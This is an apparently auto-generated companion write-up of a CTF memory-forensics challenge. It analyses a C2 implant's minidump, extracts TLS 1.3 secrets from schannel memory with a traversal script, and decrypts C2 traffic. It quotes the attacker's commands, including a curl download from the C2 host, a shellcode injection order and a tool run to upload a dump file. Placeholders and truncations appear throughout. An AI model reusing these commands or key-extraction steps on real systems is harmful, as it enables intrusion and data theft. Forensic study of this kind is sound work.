# Remnant

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2C1028DC16C7AC06`
> Repository: hackthebox/cyber-apocalypse-ctf-2026
> Original path: forensics/Remnant/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/forensics/Remnant/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `memory_forensics`
**Platform:** Cyber Apocalypse CTF 2026
**Difficulty:** 

## Description

Remnant 31th Jan 2026 Prepared By: bquanman Challenge Author(s): bquanman Difficulty: Hard Classification: Official

## Concept

We'll use WinDbg to gain an overview of the file The file was dumped from the so.exe process running on Windows 10 Version 26100 (which is actually Windows 11) Displaying information about the Process Environment Block: We obtain the computer name JUMP01 and the process command line appears to be establishing a connection to a C2 server: "C:\Windows\Temp\so.exe" update.microsoft-windows.com 8443 https Using the lm command to list modules loaded into the process and view detailed information about the so module Dumping so.exe for executable analysis The strings in the file and the description ProjectX Executable lead us to the repository https://github.com/maxDcb/C2Implant, revealing that so.

## Objective

The primary objective of this challenge is to decrypt TLS 1.2 and TLS 1.3 traffic, replay RDP sessions, and analyze C2 communications to understand the attacker's actions. The final goal is to utilize the Google Drive API to retrieve exfiltrated files.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Process Minidump Analysis
- Process Minidump Analysis (command 2)
- Process Minidump Analysis (command 3)
- Decrypting Exploration C2 Traffic (TLS 1.3)

## Tools

curl, python, strings, file, wireshark

## Phases

### analysis: Process Minidump Analysis

We'll use WinDbg to gain an overview of the file The file was dumped from the so.exe process running on Windows 10 Version 26100 (which is actually Windows 11) Displaying information about the Process Environment Block: We obtain the computer name JUMP01 and the process command line appears to be establishing a connection to a C2 server: "C:\Windows\Temp\so.exe" update.microsoft-windows.com 8443 https Using the lm command to list modules loaded into the process and view detailed information abou

Documented artifact:
STACK_COMMAND: ~0s; .ecxr ; kb
SYMBOL_NAME:  so+10c81
MODULE_NAME: so
IMAGE_NAME:  so.exe
FAILURE_BUCKET_ID:  BREAKPOINT_80000003_so.exe!Unknown
OS_VERSION:  10.0.26100.1
BUILDLAB_STR:  ge_release
OSPLATFORM_TYPE:  x64
OSNAME:  Windows 10
IMAGE_VERSION:  {target_ip}

**Expected:** .writemem C:\Windows\Temp\so_dump.exe 00007ff7`bc4d0000 L?89000

### analysis: Process Minidump Analysis (command 2)

We'll use WinDbg to gain an overview of the file The file was dumped from the so.exe process running on Windows 10 Version 26100 (which is actually Windows 11) Displaying information about the Process Environment Block: We obtain the computer name JUMP01 and the process command line appears to be establishing a connection to a C2 server: "C:\Windows\Temp\so.exe" update.microsoft-windows.com 8443 https Using the lm command to list modules loaded into the process and view detailed information abou

```bash
0:000> !peb
PEB at 0000000000227000
....................
    CurrentDirectory:  'C:\WINDOWS\system32\'
    WindowTitle:  'C:\Windows\Temp\so.exe'
    ImageFile:    'C:\Windows\Temp\so.exe'
    CommandLine:  '"C:\Windows\Temp\so.exe" update.microsoft-windows.com 8443 https'
    DllPath:      ''
    Environment:  0000000000562740
        ALLUSERSPROFILE=C:\ProgramData
        APPDATA=C:\WINDOWS\system32\config\systemprofile\AppData\Roaming
        ChocolateyInstall=C:\ProgramData\chocolatey
        CommonProgramFiles=C:\Program Files\Common Files
        CommonProgramFiles(x86)=C:\Program Files (x86)\Common Files
        CommonProgramW6432=C:\Program Files\Common Files
        COMPUTERNAME=JUMP01
.....................
```

**Expected:** .writemem C:\Windows\Temp\so_dump.exe 00007ff7`bc4d0000 L?89000

### analysis: Process Minidump Analysis (command 3)

We'll use WinDbg to gain an overview of the file The file was dumped from the so.exe process running on Windows 10 Version 26100 (which is actually Windows 11) Displaying information about the Process Environment Block: We obtain the computer name JUMP01 and the process command line appears to be establishing a connection to a C2 server: "C:\Windows\Temp\so.exe" update.microsoft-windows.com 8443 https Using the lm command to list modules loaded into the process and view detailed information abou

```bash
0:000> lmDvmso
Browse full module list
start             end                 module name
00007ff7`bc4d0000 00007ff7`bc559000   so       C (export symbols)       so.exe
    Loaded symbol image file: so.exe
    Image path: C:\Windows\Temp\so.exe
    Image name: so.exe
    Browse all global symbols  functions  data  Symbol Reload
    Timestamp:        Wed Oct 15 19:32:45 2025 (68EF946D)
    CheckSum:         00000000
    ImageSize:        00089000
    Mapping Form:     Loaded
    File version:     {target_ip}
    Product version:  {target_ip}
    File flags:       0 (Mask 3F)
    File OS:          4 Unknown Win32
    File type:        1.0 App
    File date:        00000000.00000000
    Translations:     0409.04e4
    Information from resource tables:
        CompanyName:      Your Company Name
        ProductName:      ProjectX
        InternalName:     ProjectX
        OriginalFilename: ProjectX.exe
        ProductVersion:   1.0.0
        FileVersion:      {target_ip}
        FileDescription:  ProjectX Executable
```

**Expected:** .writemem C:\Windows\Temp\so_dump.exe 00007ff7`bc4d0000 L?89000

### exploitation: Decrypting Exploration C2 Traffic (TLS 1.3)

Based on the program parameters update.microsoft-windows.com 8443 https, it establishes a connection to the ExplorationC2 server at update.microsoft-windows.com on port 8443 using HTTPS. The TLS traffic is encrypted using Schannel with the server's certificate and private key. Furthermore, the encryption visible from the Server Hello packet shows it uses TLS 1.3 with Cipher Suite: TLS_AES_256_GCM_SHA384, meaning that even if we had the private key, it would not be sufficient to decrypt the traff

Documented artifact:
CLIENT_HANDSHAKE_TRAFFIC_SECRET  
SERVER_HANDSHAKE_TRAFFIC_SECRET  
EXPORTER_SECRET  
CLIENT_TRAFFIC_SECRET  
SERVER_TRAFFIC_SECRET

**Expected:** shows it uses TLS 1.

### analysis: Method 1: BDDD -> 3lss -> RUUU -> YKSM -> secret

Based on this research, we will scan and traverse linked structures in schannel memory to extract TLS secrets following the chain from BDDD → 3lss → RUUU → YKSM This must be performed in virtual memory, so we use WinDbg for manual searching: Search for the BDDD string in the entire dump Choose any address to continue, here I select 000000000061d984 Display 30 bytes after BDDD 0x10 90 46 63 00 00 00 00 00: pointer to 3lss = 0x634690 (since the pointer points to the beginning of allocation, the st

```c
var get_secret_from_BDDD = function(struct_BDDD){
	var struct_3lss = struct_BDDD.add(0x10).readPointer();
	var struct_RUUU = struct_3lss.add(0x20).readPointer();
	var struct_YKSM = struct_RUUU.add(0x10).readPointer();
	var secret_ptr = struct_YKSM.add(0x18).readPointer();
	return secret_ptr.readByteArray(48);
}
```

### analysis: Method 1: BDDD -> 3lss -> RUUU -> YKSM -> secret (command 2)

Based on this research, we will scan and traverse linked structures in schannel memory to extract TLS secrets following the chain from BDDD → 3lss → RUUU → YKSM This must be performed in virtual memory, so we use WinDbg for manual searching: Search for the BDDD string in the entire dump Choose any address to continue, here I select 000000000061d984 Display 30 bytes after BDDD 0x10 90 46 63 00 00 00 00 00: pointer to 3lss = 0x634690 (since the pointer points to the beginning of allocation, the st

Documented artifact:
0:000> s -a 0 L?7fffffffffffffff "BDDD"
00000000`0061d894  42 44 44 44 00 00 00 00-01 00 00 00 00 0e 5f 00  BDDD.........._.
00000000`0061d984  42 44 44 44 00 00 00 00-01 00 00 00 90 46 63 00  BDDD.........Fc.
00000000`0061d9b4  42 44 44 44 00 00 00 00-01 00 00 00 50 bf 19 01  BDDD........P...
00000000`0061d9e4  42 44 44 44 00 00 00 00-01 00 00 00 10 45 63 00  BDDD.........Ec.
...............

### analysis: Method 1: BDDD -> 3lss -> RUUU -> YKSM -> secret (command 3)

Based on this research, we will scan and traverse linked structures in schannel memory to extract TLS secrets following the chain from BDDD → 3lss → RUUU → YKSM This must be performed in virtual memory, so we use WinDbg for manual searching: Search for the BDDD string in the entire dump Choose any address to continue, here I select 000000000061d984 Display 30 bytes after BDDD 0x10 90 46 63 00 00 00 00 00: pointer to 3lss = 0x634690 (since the pointer points to the beginning of allocation, the st

Documented artifact:
0:000> db 00000000`0061d984 L30
00000000`0061d984  42 44 44 44 00 00 00 00-01 00 00 00 90 46 63 00  BDDD.........Fc.
00000000`0061d994  00 00 00 00 90 68 5d 00-00 00 00 00 00 00 00 00  .....h].........
00000000`0061d9a4  00 00 00 00 34 4d c7 74-00 4b 00 90 20 00 00 00  ....4M.t.K.. ...

### analysis: Method 2: 3lss -> KDBM -> secret

According to a small discovery I made, when the program executes, bcrypt.dll/bcryptprimitives.dll is loaded, which is the library containing the actual implementation of cryptographic algorithms. Within this library, the _BCRYPT_KEY_DATA_BLOB_HEADER structure is used to store secrets, and when dumping the memory of the lsass process or the main program process, we have the opportunity to find these structures containing TLS session keys. The _BCRYPT_KEY_DATA_BLOB_HEADER structure according to th

Documented artifact:
private struct BCRYPT_KEY_DATA_BLOB_HEADER
        {
            public uint dwMagic;
            public uint dwVersion;
            public uint cbKeyData;

            public const uint BCRYPT_KEY_DATA_BLOB_MAGIC = 0x4d42444b; ///Key Data Blob Magic (KDBM)
            public const uint BCRYPT_KEY_DATA_BLOB_VERSION1 = 0x1;
        }

**Expected:** we see it is also located within a structure with the 3lss magic byte.

### analysis: Grabbing TLS Secrets

Using the two methods above, we can extract the secrets from the process minidump at the following addresses: (tls1.3_extract.py) After removing duplicates, we have 3 secrets: b758582b5f5645d6df58eac96d6577f2c3b962d2d0d05abbbc25f0054650fe09999f0dea2ea7330f9081eb024ece71e4, 87722c52e879a0f85e8c9a2cc82d298fcebb515c96e454dd17157999c0e2e681869a27766db07552c54151adf4ae81b8, 2d41c3e7a9cb7b2ff2f70b644bff1aeeb0baecab7af72d96c58a27d0ba99790ebaa82a2e65f2eafc1bb02a3ee600848e These 3 secrets correspond to E

Documented artifact:
=====method 1=====
0x24ee34: b758582b5f5645d6df58eac96d6577f2c3b962d2d0d05abbbc25f0054650fe09999f0dea2ea7330f9081eb024ece71e4
0x24e7b4: 87722c52e879a0f85e8c9a2cc82d298fcebb515c96e454dd17157999c0e2e681869a27766db07552c54151adf4ae81b8
0x24eff4: 2d41c3e7a9cb7b2ff2f70b644bff1aeeb0baecab7af72d96c58a27d0ba99790ebaa82a2e65f2eafc1bb02a3ee600848e
=====method 2=====
0x1d2b62: b758582b5f5645d6df58eac96d6577f2c3b962d2d0d05abbbc25f0054650fe09999f0dea2ea7330f9081eb024ece71e4
0x1d2c12: 87722c52e879a0f85e8c9a2cc82d298fcebb515c96e454dd17157999c0e2e681869a27766db07552c54151adf4ae81b8
0x1d314a: 2d41c3e7a9cb7b2ff2f70b644bff1aeeb0baecab7af72d96c58a27d0ba99790ebaa82a2e65f2eafc1bb02a3ee600848e
0x20f8ca: b758582b5f5645d6df58eac96d6577f2c3b962d2d0d05abbbc25f0054650fe09999f0dea2ea7330f9081eb024ece71e4
0x20f97a: 87722c52e879a0f85e8c9a2cc82d298fcebb515c96e454dd17157999c0e2e681869a27766db07552c54151adf4ae81b8
0x20feb2: 2d41c3e7a9cb7b2ff2f70b644bff1aeeb0baecab7af72d96c58a27d0ba99790ebaa82a2e6

**Expected:** CLIENT_TRAFFIC_SECRET_0 0A6D7B6BBD25BCCE8C4B6D60BB6C6FB237E6956D4F0BDBB65D03CF14DE312C0D 87722C52E879A0F85E8C9A2CC82D298FCEBB515C96E454DD17157999C0E2E681869A27766DB07552C54151ADF4AE81B8
SERVER_TRAFFIC_SECRET_0 0A6D7B6BBD25BCCE8C4B6D60BB6C6FB237E6956D4F0BDBB65D03CF14DE312C0D B758582B5F5645D6DF58EAC96D6577F2C3B962D2D0D05ABBBC25F0054650FE09999F0DEA2EA7330F9081EB024ECE71E4

### analysis: Grabbing TLS Secrets (command 2)

Using the two methods above, we can extract the secrets from the process minidump at the following addresses: (tls1.3_extract.py) After removing duplicates, we have 3 secrets: b758582b5f5645d6df58eac96d6577f2c3b962d2d0d05abbbc25f0054650fe09999f0dea2ea7330f9081eb024ece71e4, 87722c52e879a0f85e8c9a2cc82d298fcebb515c96e454dd17157999c0e2e681869a27766db07552c54151adf4ae81b8, 2d41c3e7a9cb7b2ff2f70b644bff1aeeb0baecab7af72d96c58a27d0ba99790ebaa82a2e65f2eafc1bb02a3ee600848e These 3 secrets correspond to E

Documented artifact:
CLIENT_TRAFFIC_SECRET  
SERVER_TRAFFIC_SECRET

**Expected:** CLIENT_TRAFFIC_SECRET_0 0A6D7B6BBD25BCCE8C4B6D60BB6C6FB237E6956D4F0BDBB65D03CF14DE312C0D 87722C52E879A0F85E8C9A2CC82D298FCEBB515C96E454DD17157999C0E2E681869A27766DB07552C54151ADF4AE81B8
SERVER_TRAFFIC_SECRET_0 0A6D7B6BBD25BCCE8C4B6D60BB6C6FB237E6956D4F0BDBB65D03CF14DE312C0D B758582B5F5645D6DF58EAC96D6577F2C3B962D2D0D05ABBBC25F0054650FE09999F0DEA2EA7330F9081EB024ECE71E4

### exploitation: Analyzing and Decrypting Exploration C2

From the ExplorationC2 source code, we observe that the implant sends information back to the listener by POSTing aspx files to the server, with content encrypted using XOR with the key dfsdgferhzdzxczevre5595485sdg and base64 encoding Therefore, to decrypt we simply need to reverse the process: decode base64 and XOR with the same key dfsdgferhzdzxczevre5595485sdg One of the decrypted commands sent from the listener reveals the behavior of injecting shellcode into a legitimate process: The JSON

**Expected:** [{"BH":"utUa5ERcnzZ3aMTinTqHMQwIxcezXaw4","SS":[{"CM":"-r /clt/klg.bin 7628 ","DA":"6JMTBACTEwQASI1JVIKlkLyLYDw71NyE/NYI3oTmJxGNNRyzRlIApBkAAAAAJf4YOLUFEdcpJk8gKX8LOkVmzhxYmsX9UhAOJoZhGZSOpCeaFtYjltQECkUxr2IvQJiVuWuo[...REDACTED...]JK8FbwwAAAAAAAAAAAA==","IF":"L2NsdC9rbGcuYmlu","INS":"inject","PI":7628,"UID":"3Sm8jKjt"}]}]

### analysis: A3: `f77d42ed3d0bd6888cb85d742ba8ef19`

Next, the attacker downloads the CloudSyncer.7z file from update.microsoft-windows.com:8888 and extracts it with the password owersyncer. They then run the newly extracted CloudSyncer.exe program to upload the error.dmp file with compression option, apparently to exfiltrate data to the C2. Extracting CloudSyncer.7z from HTTP traffic in the pcap and extracting it with the password owersyncer gives us CloudSyncer.exe for malware analysis.

**Expected:** [{"BH":"utUa5ERcnzZ3aMTinTqHMQwIxcezXaw4","SS":[{"CM":"curl update.microsoft-windows.com:8888/CloudSyncer.7z -o \"C:\\Windows\\Temp\\CloudSyncer.7z\"","INS":"shell","UID":"WpSkEMfZ"}]}]

[{"BH":"utUa5ERcnzZ3aMTinTqHMQwIxcezXaw4","SS":[{"CM":"&\"C:\\Program Files\\7-Zip\\7z.exe\" x \"C:\\Windows\\Temp\\CloudSyncer.7z\" -powersyncer -o\"C:\\Windows\\Temp\" -y | write-output ","INS":"powershell","UID":"XWyv0cWV"}]}]

[{"BH":"utUa5ERcnzZ3aMTinTqHMQwIxcezXaw4","SS":[{"CM":"&\"C:\\Windows\\Temp\\CloudSyncer.exe\" upload \"C:\\Windows\\Temp\\error.dmp\" --compress | write-output ","INS":"powershell","UID":"ez1esjSY"}]}]

## Source

- Repository: `hackthebox/cyber-apocalypse-ctf-2026`
- Path: `forensics/Remnant/README.md`
- Commit: `9f0a3510866870cff3447ad1a21645c1c911d753`
- URL: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/forensics/Remnant/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
